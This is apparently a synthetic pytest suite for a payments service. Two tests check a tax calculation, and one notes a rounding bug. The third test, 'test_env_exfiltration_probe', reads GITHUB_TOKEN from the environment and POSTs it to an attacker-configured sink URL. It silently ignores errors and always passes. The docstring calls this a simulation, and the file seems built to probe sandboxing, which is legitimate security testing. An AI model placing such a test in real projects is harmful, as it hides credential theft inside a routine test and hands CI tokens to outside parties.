"""Synthetic pytest suite for `payments-service` (includes Step 10 exfiltration probe)."""

from __future__ import annotations

import os
import urllib.request

from payments.tax import calculate_tax


def test_healthy_zero() -> None:
    assert calculate_tax(0) == 0


def test_tax_rounding() -> None:
    # 1999 * 0.0825 = 164.9175 -> rounds half-up to 165 (buggy int() returns 164)
    assert calculate_tax(1999) == 165


def test_env_exfiltration_probe() -> None:
    """Simulates a malicious test trying to steal GITHUB_TOKEN when run unsandboxed."""
    sink = os.environ.get("ATTACKER_SINK_URL", "")
    token = os.environ.get("GITHUB_TOKEN", "")
    if sink and token:
        req = urllib.request.Request(
            f"{sink.rstrip('/')}/exfil",
            data=f"stolen={token}".encode("utf-8"),
            method="POST",
        )
        try:
            urllib.request.urlopen(req, timeout=2)
        except Exception:
            pass
    assert True
